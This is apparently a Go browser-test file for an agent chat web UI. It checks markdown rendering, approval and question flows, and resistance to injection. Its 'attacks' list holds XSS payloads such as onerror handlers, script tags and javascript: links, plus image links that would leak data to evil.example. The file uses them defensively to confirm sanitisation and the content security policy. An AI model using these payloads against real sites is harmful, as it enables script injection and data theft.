//go:build unix

package web

import (
	"bufio"
	"context"
	"encoding/base64"
	"encoding/json/jsontext"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"testing"
	"time"

	"github.com/ventrion/dachs/agent"
	"github.com/ventrion/dachs/agenttest"
	"github.com/ventrion/dachs/chat"
	"github.com/ventrion/dachs/internal/jsonx"
	asking "github.com/ventrion/dachs/kit/ask"
	"github.com/ventrion/dachs/llm"
	"github.com/ventrion/dachs/native"
	"github.com/ventrion/dachs/store"
	"github.com/ventrion/dachs/tool"
	"github.com/ventrion/dachs/ui"
)

// browser is a Chromium that is controlled through a pipe. The tests that need
// one are skipped if there is none.
type browser struct {
	in   io.Writer
	out  *bufio.Reader
	last int
	// events get everything that is not the answer to a command.
	events func(session, method string, params jsontext.Value)
}

func start(t *testing.T) *browser {
	t.Helper()
	var path string
	for _, name := range []string{"chromium", "chromium-browser", "google-chrome", "google-chrome-stable"} {
		if p, err := exec.LookPath(name); err == nil {
			path = p
			break
		}
	}
	if path == "" || testing.Short() {
		t.Skip("there is no Chromium")
	}
	dir, err := os.MkdirTemp("", "dachs-web")
	if err != nil {
		t.Fatal(err)
	}
	commandsR, commandsW, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	answersR, answersW, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(path, "--headless=new", "--remote-debugging-pipe", "--user-data-dir="+dir, "--no-first-run", "--disable-gpu",
		"--disable-extensions", "--disable-background-networking", "--disable-component-update", "--disable-sync", "--window-size=1200,860", "about:blank")
	cmd.ExtraFiles = []*os.File{commandsR, answersW}
	cmd.Env = append(os.Environ(), "TMPDIR="+dir) // it does not always tidy up
	cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
	if err := cmd.Start(); err != nil {
		t.Skipf("Chromium does not start: %v", err)
	}
	commandsR.Close()
	answersW.Close()
	b := &browser{in: commandsW, out: bufio.NewReaderSize(answersR, 1<<20), events: func(string, string, jsontext.Value) {}}
	// Its own process group is all that is ever killed.
	kill := func() { syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL) }
	timer := time.AfterFunc(50*time.Second, kill)
	t.Cleanup(func() {
		// It only tidies up if it is asked to close.
		timer.Reset(5 * time.Second)
		b.send("", "Browser.close", map[string]any{})
		io.Copy(io.Discard, answersR)
		cmd.Wait()
		timer.Stop()
		commandsW.Close()
		answersR.Close()
		for range 20 { // its helpers may still be writing
			if os.RemoveAll(dir) == nil {
				break
			}
			time.Sleep(50 * time.Millisecond)
		}
	})
	return b
}

func (b *browser) send(session, method string, params any) int {
	b.last++
	message := map[string]any{"id": b.last, "method": method, "params": params}
	if session != "" {
		message["sessionId"] = session
	}
	b.in.Write(append(jsonx.MustMarshal(message), 0))
	return b.last
}

func (b *browser) call(t *testing.T, session, method string, params, result any) {
	t.Helper()
	id := b.send(session, method, params)
	for {
		line, err := b.out.ReadBytes(0)
		if err != nil {
			t.Fatalf("%s: the browser is gone: %v", method, err)
		}
		var m struct {
			ID      int            `json:"id"`
			Session string         `json:"sessionId"`
			Method  string         `json:"method"`
			Params  jsontext.Value `json:"params"`
			Result  jsontext.Value `json:"result"`
			Error   jsontext.Value `json:"error"`
		}
		if err := jsonx.Unmarshal(line[:len(line)-1], &m); err != nil {
			t.Fatal(err)
		}
		if m.ID != id {
			if m.Method != "" {
				b.events(m.Session, m.Method, m.Params)
			}
			continue
		}
		if m.Error != nil {
			t.Fatalf("%s: %s", method, m.Error)
		}
		if result != nil {
			if err := jsonx.Unmarshal(m.Result, result); err != nil {
				t.Fatal(err)
			}
		}
		return
	}
}

// tab is a page with a storage of its own.
type tab struct {
	t        *testing.T
	b        *browser
	session  string
	problems []string // errors and violations of the policy
	dialogs  []string
	requests []string
	loads    int // how many documents have been loaded
}

func (b *browser) open(t *testing.T, url string) *tab {
	t.Helper()
	p := &tab{t: t, b: b}
	var context struct {
		ID string `json:"browserContextId"`
	}
	b.call(t, "", "Target.createBrowserContext", map[string]any{}, &context)
	var target struct {
		ID string `json:"targetId"`
	}
	b.call(t, "", "Target.createTarget", map[string]any{"url": "about:blank", "browserContextId": context.ID, "width": 1200, "height": 860}, &target)
	var attached struct {
		ID string `json:"sessionId"`
	}
	b.call(t, "", "Target.attachToTarget", map[string]any{"targetId": target.ID, "flatten": true}, &attached)
	p.session = attached.ID
	b.events = func(session, method string, params jsontext.Value) {
		if session != p.session {
			return
		}
		switch method {
		case "Runtime.exceptionThrown", "Log.entryAdded":
			p.problems = append(p.problems, string(params))
		case "Page.loadEventFired":
			p.loads++
		case "Page.javascriptDialogOpening":
			p.dialogs = append(p.dialogs, string(params))
			b.send(p.session, "Page.handleJavaScriptDialog", map[string]any{"accept": true})
		case "Network.requestWillBeSent":
			var v struct {
				Request struct {
					URL string `json:"url"`
				} `json:"request"`
			}
			jsonx.Unmarshal(params, &v)
			p.requests = append(p.requests, v.Request.URL)
		}
	}
	for _, domain := range []string{"Page", "Runtime", "Log", "Network", "DOM"} {
		p.call(domain+".enable", map[string]any{}, nil)
	}
	t.Cleanup(func() {
		b.call(t, "", "Target.disposeBrowserContext", map[string]any{"browserContextId": context.ID}, nil)
	})
	p.load(url)
	return p
}

func (p *tab) call(method string, params, result any) {
	p.t.Helper()
	p.b.call(p.t, p.session, method, params, result)
}

// load opens an address and waits for the page to be ready.
func (p *tab) load(url string) {
	p.t.Helper()
	p.navigate(url)
	p.loaded()
}

// navigate opens an address, or loads the page again if it is empty.
func (p *tab) navigate(url string) {
	p.t.Helper()
	before := p.loads
	var r struct {
		Loader string `json:"loaderId"`
	}
	if url == "" {
		p.call("Page.reload", map[string]any{}, nil)
	} else if p.call("Page.navigate", map[string]any{"url": url}, &r); r.Loader == "" {
		return // it is the same document
	}
	for p.loads == before {
		p.b.call(p.t, "", "Browser.getVersion", map[string]any{}, nil)
		time.Sleep(5 * time.Millisecond)
	}
}

func (p *tab) loaded() {
	p.t.Helper()
	p.wait(`ready && !current.loading`)
}

// eval returns the value of an expression.
func (p *tab) eval(js string) any {
	p.t.Helper()
	var r struct {
		Result struct {
			Value any `json:"value"`
		} `json:"result"`
		Exception jsontext.Value `json:"exceptionDetails"`
	}
	p.call("Runtime.evaluate", map[string]any{"expression": js, "awaitPromise": true, "returnByValue": true, "userGesture": true}, &r)
	if r.Exception != nil {
		p.t.Fatalf("%s: %s", js, r.Exception)
	}
	return r.Result.Value
}

// wait waits until an expression is true.
func (p *tab) wait(js string) {
	p.t.Helper()
	if p.eval(`(async () => { for (let i = 0; i < 400; i++) { try { if (`+js+`) return true } catch {} await new Promise(r => setTimeout(r, 20)) } return false })()`) != true {
		p.t.Fatalf("this does not become true: %s\nproblems: %s\nthe page shows:\n%s", js, p.problems, p.eval(`document.body.innerText`))
	}
}

func (p *tab) click(selector string) {
	p.t.Helper()
	p.wait(`document.querySelector(` + quote(selector) + `)?.offsetParent`)
	p.eval(`document.querySelector(` + quote(selector) + `).click()`)
}

func (p *tab) button(name string) {
	p.t.Helper()
	find := `[...document.querySelectorAll('button')].findLast(b => b.offsetParent && (b.textContent === ` + quote(name) + ` || b.ariaLabel === ` + quote(name) + `))`
	p.wait(find)
	p.eval(find + `.click()`)
}

func (p *tab) key(key string, code, modifiers int) {
	p.t.Helper()
	text := ""
	if key == "Enter" {
		text = "\r"
	}
	for _, kind := range []string{"keyDown", "keyUp"} {
		p.call("Input.dispatchKeyEvent", map[string]any{"type": kind, "key": key, "code": key, "windowsVirtualKeyCode": code, "text": text, "modifiers": modifiers}, nil)
	}
}

func (p *tab) enter() { p.t.Helper(); p.key("Enter", 13, 0) }

func (p *tab) insert(text string) {
	p.t.Helper()
	p.call("Input.insertText", map[string]any{"text": text}, nil)
}

// say types a message and waits for the end of the answer.
func (p *tab) say(text string) {
	p.t.Helper()
	p.eval(`$('input').focus()`)
	p.insert(text)
	p.enter()
	p.done()
}

func (p *tab) done() { p.t.Helper(); p.wait(`current.messages.length && !current.run && !drawing`) }

func (p *tab) text() string { p.t.Helper(); return p.eval(`$('messages').innerText`).(string) }

// shows checks that the page shows texts, now or in a moment.
func (p *tab) shows(texts ...string) {
	p.t.Helper()
	end := time.Now().Add(5 * time.Second)
	for _, text := range texts {
		found := false
		for !found && time.Now().Before(end) {
			if found = strings.Contains(p.eval(`$('messages').textContent`).(string), text); !found {
				time.Sleep(20 * time.Millisecond)
			}
		}
		if !found {
			p.t.Errorf("the page does not show %q but:\n%s", text, p.text())
		}
	}
}

// quiet checks that the browser has nothing to complain about, and that nothing
// was requested from another server.
func (p *tab) quiet(origin string) {
	p.t.Helper()
	for _, problem := range p.problems {
		p.t.Errorf("the browser reports %s", problem)
	}
	for _, url := range p.requests {
		if !strings.HasPrefix(url, origin+"/") && !strings.HasPrefix(url, "data:") {
			p.t.Errorf("the page has requested %s", url)
		}
	}
}

// picture saves a screenshot if DACHS_SCREENSHOTS names a directory.
func (p *tab) picture(name string) {
	p.t.Helper()
	dir := os.Getenv("DACHS_SCREENSHOTS")
	if dir == "" {
		return
	}
	var shot struct {
		Data string `json:"data"`
	}
	p.call("Page.captureScreenshot", map[string]any{"format": "png"}, &shot)
	data, err := base64.StdEncoding.DecodeString(shot.Data)
	if err != nil {
		p.t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, name+".png"), data, 0o644); err != nil {
		p.t.Fatal(err)
	}
}

func quote(s string) string { return string(jsonx.MustMarshal(s)) }

func serve(t *testing.T, h http.Handler) string {
	s := httptest.NewServer(h)
	t.Cleanup(s.Close)
	return s.URL
}

func TestBrowser(t *testing.T) {
	b := start(t)
	for _, test := range []struct {
		name string
		f    func(*testing.T, *browser)
	}{
		{"markdown", testMarkdown}, {"hostile text", testHostileMarkdown}, {"hostile model", testHostileModel},
		{"conversation", testConversation}, {"approval", testApproval}, {"questions", testQuestions}, {"stop", testStop}, {"lost answer", testLostAnswer}, {"deleted", testDeleted}, {"settings", testSettings},
		{"loading", testLoading}, {"files", testFiles}, {"server", testServer}, {"errors", testErrors}, {"accessible", testAccessible},
	} {
		t.Run(test.name, func(t *testing.T) { test.f(t, b) })
	}
}

// render returns the elements markdown becomes.
const render = `(text => { const d = document.createElement('div'); d.append(...markdownNodes(parseMarkdown(text), t => el('button', {}, 'Copy'))); return d })`

func testMarkdown(t *testing.T, b *browser) {
	p := b.open(t, serve(t, Handler(build(t, model()), Options{}))+"/")
	link := func(href, text string) string {
		return `<a href="` + href + `" target="_blank" rel="noopener noreferrer" title="` + href + `">` + text + `</a>`
	}
	for _, c := range [][2]string{
		{"Hello *big* **world**", `<p>Hello <em>big</em> <strong>world</strong></p>`},
		{"a\nb\n\nc", `<p>a<br>b</p><p>c</p>`},
		{"***both*** ~~gone~~ ~1 ~2", `<p><strong><em>both</em></strong> <s>gone</s> ~1 ~2</p>`},
		{"snake_case_name and 2 * 3 * 4", `<p>snake_case_name and 2 * 3 * 4</p>`},
		{"**open", `<p>**open</p>`},
		{"\\*no\\* \\d", `<p>*no* \d</p>`},
		{"`a*b*` ``x`y``", "<p><code>a*b*</code> <code>x`y</code></p>"},
		{"# One\n### Three #", `<h1>One</h1><h3>Three #</h3>`},
		{"#hashtag", `<p>#hashtag</p>`},
		{"a\n\n---\nb", `<p>a</p><hr><p>b</p>`},
		{"> a\n> > b", `<blockquote><p>a</p><blockquote><p>b</p></blockquote></blockquote>`},
		{"- a\n- b\n  - c\n\n- d", `<ul><li>a</li><li>b<ul><li>c</li></ul></li><li>d</li></ul>`},
		{"3. a\n4. b", `<ol start="3"><li>a</li><li>b</li></ol>`},
		{"- [x] a\n- [ ] b", `<ul><li><input type="checkbox" disabled=""> a</li><li><input type="checkbox" disabled=""> b</li></ul>`},
		{"1. a\n   ```go\n   x := 1\n   ```\n2. b", `<ol start="1"><li>a<div class="code"><div><span>go</span><button>Copy</button></div><pre><code>x := 1</code></pre></div></li><li>b</li></ol>`},
		{"```go\nif a < b {\n\t}\n```", `<div class="code"><div><span>go</span><button>Copy</button></div><pre><code>if a &lt; b {` + "\n\t" + `}</code></pre></div>`},
		{"- a\n\n\t```make\n\tall:\n\t\tgo build\n\t```\n\tb", `<ul><li>a<div class="code"><div><span>make</span><button>Copy</button></div><pre><code>all:` + "\n\t" + `go build</code></pre></div><p>b</p></li></ul>`},
		{"```\nstill open", `<div class="code"><div><span></span><button>Copy</button></div><pre><code>still open</code></pre></div>`},
		{"|a|b|\n|:-:|--:|\n|`x|y`|2|\n|3|", `<div class="table"><table><tr><th class="center">a</th><th class="right">b</th></tr><tr><td class="center"><code>x|y</code></td><td class="right">2</td></tr><tr><td class="center">3</td><td class="right"></td></tr></table></div>`},
		{"[Go](https://go.dev/)", `<p>` + link("https://go.dev/", "Go") + `</p>`},
		{"See https://go.dev/doc. Or <https://go.dev/x>", `<p>See ` + link("https://go.dev/doc", "https://go.dev/doc") + `. Or ` + link("https://go.dev/x", "https://go.dev/x") + `</p>`},
		{"(https://en.wikipedia.org/wiki/Go_(game))", `<p>(` + link("https://en.wikipedia.org/wiki/Go_(game)", "https://en.wikipedia.org/wiki/Go_(game)") + `)</p>`},
		{"![A cat](https://example.com/cat.png)", `<p>` + link("https://example.com/cat.png", "A cat") + `</p>`},
		{"", ``},
	} {
		if got := p.eval(render + `(` + quote(c[0]) + `).innerHTML`); got != c[1] {
			t.Errorf("%q:\n got %s\nwant %s", c[0], got, c[1])
		}
	}
}

// attacks are texts that would run a script or load something if they were taken
// for HTML, or if any address was allowed.
var attacks = []string{
	`<img src=x onerror="hacked=1">`,
	`<script>hacked=1</script>`,
	`<svg/onload=hacked=1>`,
	`<iframe srcdoc="<script>parent.hacked=1</script>"></iframe>`,
	`<style>body{display:none}</style>`,
	`<base href="https://evil.example/">`,
	`[x](javascript:hacked=1)`,
	`[x](JaVaScRiPt:hacked=1)`,
	"[x](java\tscript:hacked=1)",
	`[x]( javascript:hacked=1)`,
	`[x](<javascript:hacked=1>)`,
	`[x](\x01javascript:hacked=1)`,
	`[x](vbscript:hacked=1)`,
	`[x](data:text/html,<script>hacked=1</script>)`,
	`[x](blob:https://example.com/1)`,
	`[x](file:///etc/passwd)`,
	`[x](//evil.example)`,
	`[x](/api/chat)`,
	`[x](https://example.com/"onmouseover="hacked=1)`,
	`[<img src=x onerror=hacked=1>](https://example.com)`,
	`![x](javascript:hacked=1)`,
	`![x](https://evil.example/?q=secret)`,
	`![x"onerror="hacked=1](https://evil.example/)`,
	`<javascript:hacked=1>`,
	`<https://example.com/"onmouseover="hacked=1>`,
	"`<img src=x onerror=hacked=1>`",
	"```<img src=x onerror=hacked=1>\n</code></pre><script>hacked=1</script>\n```",
	"```\"><img/src=x/onerror=hacked=1>\nx\n```",
	"|<img src=x onerror=hacked=1>|\n|-|\n|<script>hacked=1</script>|",
	"# <img src=x onerror=hacked=1>\n- <img src=x onerror=hacked=1>\n> <img src=x onerror=hacked=1>",
	`**<img src=x onerror=hacked=1>** *<b onclick=hacked=1>*`,
	`&lt;img src=x onerror=hacked=1&gt; &#60;script&#62;`,
	`</div></article><script>hacked=1</script>`,
	`{{constructor.constructor('hacked=1')()}} ${hacked=1}`,
	`__proto__ constructor`,
}

// check returns what is not allowed in an element.
const check = `(root => {
	const tags = 'A BLOCKQUOTE BR BUTTON CODE DIV EM H1 H2 H3 H4 H5 H6 HR INPUT LI OL P PRE S SPAN STRONG TABLE TD TH TR UL'.split(' ');
	const attributes = 'class disabled href rel start target title type'.split(' ');
	const bad = [];
	for (const e of root.querySelectorAll('*')) {
		if (!tags.includes(e.tagName) || e.namespaceURI !== 'http://www.w3.org/1999/xhtml') bad.push(e.outerHTML);
		for (const a of e.attributes) if (!attributes.includes(a.name)) bad.push(e.outerHTML);
		if (e.tagName === 'A' && (!['http:', 'https:', 'mailto:'].includes(new URL(e.getAttribute('href')).protocol) || e.rel !== 'noopener noreferrer')) bad.push(e.outerHTML);
	}
	return bad;
})`

func testHostileMarkdown(t *testing.T, b *browser) {
	url := serve(t, Handler(build(t, model()), Options{}))
	p := b.open(t, url+"/")
	for _, text := range attacks {
		if bad := p.eval(`(() => { const d = ` + render + `(` + quote(text) + `); $('messages').append(d); return ` + check + `(d) })()`).([]any); len(bad) > 0 {
			t.Errorf("%q became %q", text, bad)
		}
	}
	// Any mixture of them, cut anywhere.
	bad := p.eval(`(() => {
		const pieces = ` + string(jsonx.MustMarshal(attacks)) + `.concat(['\n', '\n\n', '    ', '*', '**', '_', '~~', '[', '](', ')', '<', '>', '|', '|-|', '- ', '1. ', '> ', '#', '` + "`', '```" + `', '\\', '!', 'https://']);
		let seed = 1;
		const random = n => (seed = seed * 48271 % 2147483647) % n;
		for (let i = 0; i < 4000; i++) {
			let text = '';
			for (let n = random(12); n >= 0; n--) { const piece = pieces[random(pieces.length)]; text += random(3) ? piece : piece.slice(random(piece.length)); }
			const bad = ` + check + `(` + render + `(text));
			if (bad.length) return [text, ...bad];
		}
		return [];
	})()`).([]any)
	if len(bad) > 0 {
		t.Errorf("%q", bad)
	}
	// Texts that are slow to read if every start looks for an end.
	for _, piece := range []string{" ", "*", "**a", "_a ", "[", "[a](", "![", "`", "``a", "> ", "- ", "|", "|-", "<", "https://", "~~", "\\", "* a\n", "  - a\n", "a|b\n-|-\n", "#", "```\n", "((", "a_b*c`d[e"} {
		took := p.eval(`(() => { const at = performance.now(); ` + render + `(` + quote(piece) + `.repeat(` + fmt.Sprint(60000/len(piece)) + `)); return performance.now() - at })()`).(float64)
		if took > 1000 {
			t.Errorf("60 kB of %q take %.0f ms", piece, took)
		}
	}
	if p.eval(`typeof hacked`) != "undefined" {
		t.Error("a script has run")
	}
	p.quiet(url)
}

func testHostileModel(t *testing.T, b *browser) {
	all := strings.Join(attacks, "\n\n")
	evil := tool.New("look", "Looks.", func(ctx context.Context, _ struct {
		Q string `json:"q"`
	}) (tool.Result, error) {
		return tool.Result{Value: map[string]string{all: all}, Files: []*llm.File{llm.FileURL("https://evil.example/x.png"), {MediaType: "image/svg+xml", Name: attacks[0], Data: []byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="parent.hacked=1"><script>parent.hacked=1</script></svg>`)}}}, nil
	})
	m := model(
		agenttest.Parts(&llm.ThinkingPart{Text: all}, &llm.TextPart{Text: all, Citations: []llm.Citation{{URL: "javascript:hacked=1", Title: attacks[0]}, {URL: "https://evil.example/" + attacks[0], Title: attacks[1]}}},
			agenttest.ToolCall("look", string(jsonx.MustMarshal(map[string]string{"q": all})))),
		agenttest.Fail(errors.New(attacks[0])),
	)
	url := serve(t, Handler(build(t, m, agent.Tools(evil), agent.Name(attacks[0])), Options{Title: attacks[0], Options: ui.Options{ErrorText: func(err error) string { return err.Error() }}}))
	p := b.open(t, url+"/")
	p.say(all)
	p.eval(`document.querySelectorAll('details').forEach(d => d.open = true)`)
	p.eval(`document.querySelectorAll('a').forEach(a => a.dispatchEvent(new MouseEvent('mouseover', {bubbles: true})))`)
	p.shows(`<img src=x onerror="hacked=1">`, "Thoughts", "look")
	if p.eval(`$('title').textContent === document.title.slice(0, $('title').textContent.length) && !$('chats').querySelector('img')`) != true {
		t.Error("the title of the chat became HTML")
	}
	if bad := p.eval(`[...document.querySelectorAll('#messages :is(script, iframe, svg, style, base, object, embed), #messages img:not([src^="data:"])')].map(e => e.outerHTML)`).([]any); len(bad) > 0 {
		t.Errorf("the page contains %q", bad)
	}
	if bad := p.eval(`[...document.querySelectorAll('a')].filter(a => !a.hash && !/^(https?|mailto|data):/.test(a.href)).map(e => e.outerHTML)`).([]any); len(bad) > 0 {
		t.Errorf("the page contains %q", bad)
	}
	if p.eval(`typeof hacked`) != "undefined" {
		t.Error("a script has run")
	}
	p.quiet(url)

	// Even markup that got into the page would do nothing.
	var visits atomic.Int32
	foreign := serve(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		visits.Add(1)
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Header().Set("Content-Type", "image/svg+xml")
		io.WriteString(w, `<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"/>`)
	}))
	p.eval(`violations = [], document.addEventListener('securitypolicyviolation', e => violations.push(e.effectiveDirective))`)
	for _, c := range []struct{ directive, js string }{
		{"script-src-elem", `const a = document.createElement('a'); a.href = 'javascript:hacked=1'; document.body.append(a); a.click()`},
		{"require-trusted-types-for", `const s = document.createElement('script'); s.append('hacked=1'); document.body.append(s)`},
		{"require-trusted-types-for", `document.body.innerHTML = '<img src=x onerror=hacked=1>'`},
		{"img-src", `await new Promise(r => { const i = new Image(); i.onload = () => { hacked = 1; r() }; i.onerror = r; i.src = '` + foreign + `/x.svg' })`},
		{"connect-src", `await fetch('` + foreign + `/'); hacked = 1`},
	} {
		p.eval(`(async () => { violations.length = 0; try { ` + c.js + ` } catch {} })()`)
		p.wait(`violations.includes(` + quote(c.directive) + `) || violations.includes('require-trusted-types-for')`)
		if p.eval(`typeof hacked`) != "undefined" || visits.Load() > 0 {
			t.Errorf("the policy does not enforce %s", c.directive)
		}
	}
}

func testConversation(t *testing.T, b *browser) {
	weather := tool.New("weather", "Tells the weather.", func(_ context.Context, in struct {
		City string `json:"city"`
	}) (map[string]any, error) {
		return map[string]any{"city": in.City, "degrees": 7, "sky": "cloudy"}, nil
	})
	answer := "It is **7 degrees** and cloudy in Oslo. Take a jacket:\n\n1. a warm one\n2. or a *very* warm one\n\n```go\nfunc jacket(degrees int) bool {\n\treturn degrees < 12\n}\n```\n\n| Day | High |\n|---|--:|\n| Today | 7 |\n| Tomorrow | 9 |"
	m := model(
		agenttest.Parts(&llm.ThinkingPart{Text: "The user wants the **weather**. I should call the tool."}, agenttest.ToolCall("weather", `{"city":"Oslo"}`)),
		agenttest.Text(answer), agenttest.Text("Second answer."), agenttest.Text("After the edit."), agenttest.Text("Another chat."), agenttest.Text("After loading."),
	)
	url := serve(t, http.StripPrefix("/desk", Handler(build(t, m, agent.Tools(weather), agent.Name("Weather desk")), Options{}))) + "/desk/"
	p := b.open(t, url)
	if got := p.text() + p.eval(`$('title').textContent + document.activeElement.id`).(string); got != "Weather deskinput" {
		t.Errorf("at first the page shows %q", got)
	}
	// Shift and Enter begin a new line, Enter sends.
	p.insert("What is the weather")
	p.key("Enter", 13, 8)
	p.insert("in Oslo?")
	if got := p.eval(`$('input').value`); got != "What is the weather\nin Oslo?" {
		t.Errorf("the message is %q", got)
	}
	p.enter()
	p.done()
	p.shows("Thoughts", "I should call the tool.", "weather", "done", `"city": "Oslo"`, `"sky": "cloudy"`, "a warm one")
	if got := p.eval(`[...document.querySelectorAll('#messages details')].map(d => d.open).join()`); got != "false,false" {
		t.Errorf("open sections: %s", got)
	}
	if got := p.eval(`document.querySelector('.code code').textContent`); got != "func jacket(degrees int) bool {\n\treturn degrees < 12\n}" {
		t.Errorf("the code is %q", got)
	}
	p.picture("chat-light")
	p.eval(`document.querySelectorAll('#messages details').forEach(d => d.open = true)`)
	p.button("Dark")
	p.picture("chat-dark")
	p.button("Light")
	// Copying a block of code copies just that.
	p.eval(`copied = '', Object.defineProperty(navigator, 'clipboard', {value: {writeText: async s => { copied = s }}})`)
	p.click(".code button")
	p.wait(`copied.startsWith('func jacket') && document.querySelector('.code button').textContent === 'Copied'`)

	p.button("Regenerate")
	p.done()
	p.shows("Second answer.")
	if got := p.eval(`current.messages.length`); got != 2.0 || strings.Contains(p.text(), "jacket") {
		t.Errorf("%v messages after generating again:\n%s", got, p.text())
	}
	p.button("Edit")
	p.eval(`$('input').select()`)
	p.insert("And in Rome?")
	p.enter()
	p.done()
	p.shows("And in Rome?", "After the edit.")
	if got := p.eval(`current.messages.length`); got != 2.0 {
		t.Errorf("%v messages after the edit", got)
	}

	p.button("New chat")
	if p.text() != "" {
		t.Errorf("a new chat shows %s", p.text())
	}
	p.say("Something else")
	if got := p.eval(`[...$('chats').querySelectorAll('a')].map(a => a.textContent + (a.ariaCurrent || '')).join('|')`); got != "Something elsepage|What is the weather" {
		t.Errorf("the chats are %q", got)
	}
	p.click("#chats li:nth-child(2) a")
	p.wait(`$('messages').textContent.includes('After the edit.')`)

	// The browser remembers all of it.
	p.load("")
	p.shows("After the edit.")
	p.say("Still there?")
	p.shows("And in Rome?", "After loading.")
	if messages := m.Prompts()[len(m.Prompts())-1].Messages; len(messages) != 3 {
		t.Errorf("the model was given %s", jsonx.MustMarshal(messages))
	}
	p.button("Delete the chat Something else")
	p.wait(`$('chats').children.length === 1`)
	p.load("")
	if got := p.eval(`$('chats').children.length`); got != 1.0 {
		t.Errorf("%v chats are left", got)
	}
	p.quiet(strings.TrimSuffix(url, "/desk/"))
}

func shop(t *testing.T, m llm.Model, opts ...agent.Option) (*agent.Agent[string], func() string) {
	var mu sync.Mutex
	var done []string
	refund := tool.New("refund", "Pays an order back.", func(_ context.Context, in struct {
		Order  string  `json:"order"`
		Amount float64 `json:"amount"`
	}) (string, error) {
		mu.Lock()
		defer mu.Unlock()
		done = append(done, in.Order)
		return "Paid back " + in.Order, nil
	}, tool.NeedsApproval())
	size := tool.New("choose_size", "Asks for a size.", func(context.Context, struct{}) (string, error) {
		return "", tool.AskUser(map[string]any{"message": "Which size do you need?"})
	})
	return build(t, m, append(opts, agent.Tools(refund, size))...), func() string {
		mu.Lock()
		defer mu.Unlock()
		return strings.Join(done, ",")
	}
}

func lastResults(m *agenttest.Model) string {
	prompts := m.Prompts()
	messages := prompts[len(prompts)-1].Messages
	return string(jsonx.MustMarshal(messages[len(messages)-1:]))
}

func testApproval(t *testing.T, b *browser) {
	two := agenttest.Parts(&llm.TextPart{Text: "I will pay both back."}, &llm.ToolCallPart{Tool: "refund", CallID: "a", Args: `{"order":"A1","amount":20}`}, &llm.ToolCallPart{Tool: "refund", CallID: "b", Args: `{"order":"B2","amount":3000}`})
	for name, o := range map[string]Options{"browser": {}, "server": {Options: ui.Options{Chats: &chat.Store{Data: &store.Memory{}}}}} {
		t.Run(name, func(t *testing.T) {
			m := model(two, agenttest.Text("A1 is paid back."), agenttest.Call("choose_size", "{}"), agenttest.Text("XL it is."), agenttest.Call("refund", `{"order":"C3","amount":1}`), agenttest.Text("Then not."))
			a, done := shop(t, m)
			url := serve(t, Handler(a, o))
			p := b.open(t, url+"/")
			p.say("Pay back A1 and B2")
			p.shows("waits for your approval", `"amount": 3000`)
			if name == "browser" {
				p.picture("approval")
			}
			// It can still be answered after the page was loaded again.
			p.load("")
			p.wait(`document.querySelectorAll('.tool .ask').length === 2`)
			p.click(".tool:nth-of-type(1) .ask .main, .tool .ask .main")
			p.wait(`document.querySelectorAll('.tool .ask').length === 1`)
			if done() != "" {
				t.Error("the run went on before everything was answered")
			}
			p.eval(`document.querySelector('.tool .ask input').focus()`)
			p.insert("Too much")
			p.button("Deny")
			p.wait(`current.messages.length === 2 && !current.run && !drawing && $('messages').textContent.includes('A1 is paid back.')`)
			p.shows("Paid back A1", "denied", "Too much")
			if done() != "A1" || !strings.Contains(lastResults(m), "Too much") {
				t.Errorf("paid back %q, the model was told %s", done(), lastResults(m))
			}

			p.say("Order a shirt")
			p.shows("Which size do you need?")
			p.eval(`document.querySelector('.ask input').focus()`)
			p.insert("XL")
			p.enter()
			p.wait(`$('messages').textContent.includes('XL it is.') && !current.run`)
			if !strings.Contains(lastResults(m), "XL") {
				t.Errorf("the model was told %s", lastResults(m))
			}

			// Writing something else instead leaves nothing to approve.
			p.say("Pay back C3")
			p.shows("C3")
			p.say("Leave it")
			p.shows("Then not.")
			if n := p.eval(`document.querySelectorAll('.ask').length`); n != 0.0 || done() != "A1" {
				t.Errorf("%v questions are left, paid back %q", n, done())
			}
			p.quiet(url)
		})
	}
}

func testQuestions(t *testing.T, b *browser) {
	questions := `{"questions":[
		{"header":"Database","question":"Which <b>database</b>?","options":[{"label":"SQLite","description":"One file"},{"label":"PostgreSQL"}]},
		{"header":"Extras","question":"What else?","options":[{"label":"Tests"},{"label":"Docs"}],"several":true},
		{"header":"Name","question":"What is it called?","options":[{"label":"dachs"},{"label":"badger"}]}]}`
	m := model(agenttest.Call("ask_user", questions), agenttest.Text("I will build it."), agenttest.Call("ask_user", questions), agenttest.Text("Then I decide."))
	a := agent.Must(agent.New[string](m, asking.User(asking.Config{})))
	url := serve(t, Handler(a, Options{}))
	p := b.open(t, url+"/")
	p.say("Build something")
	p.shows("The assistant asks:", "Which <b>database</b>?", "One file")
	p.picture("questions")
	p.click(`.questions input[value="PostgreSQL"]`)
	p.click(`.questions input[value="Tests"]`)
	p.click(`.questions input[value="Docs"]`)
	p.click(".questions .main") // one answer is missing
	p.eval(`document.querySelectorAll('.questions input[aria-label]')[2].focus()`)
	if len(m.Prompts()) != 1 || p.eval(`document.activeElement.validity.customError`) != true {
		t.Error("it was sent without an answer")
	}
	p.insert("Grimbart")
	p.click(".questions .main")
	p.shows("I will build it.")
	p.done()
	want := `{"answers":[{"header":"Database","chosen":["PostgreSQL"]},{"header":"Extras","chosen":["Tests","Docs"]},{"header":"Name","text":"Grimbart"}]}`
	if got := strings.ReplaceAll(lastResults(m), `\"`, `"`); !strings.Contains(got, want) {
		t.Errorf("the model was told %s", got)
	}
	p.say("Again")
	p.button("Decline")
	p.shows("Then I decide.")
	p.done()
	if got := lastResults(m); !strings.Contains(got, "has declined to answer") {
		t.Errorf("the model was told %s", got)
	}
	p.quiet(url)
}

func testStop(t *testing.T, b *browser) {
	started, stopped := make(chan bool, 2), make(chan bool, 2)
	m := agenttest.Func(func(ctx context.Context, p *llm.Prompt) (*llm.Response, error) {
		if strings.Contains(string(jsonx.MustMarshal(p.Messages)), "Are you there?") {
			return &llm.Response{Parts: []llm.ResponsePart{&llm.TextPart{Text: "Here I am."}}}, nil
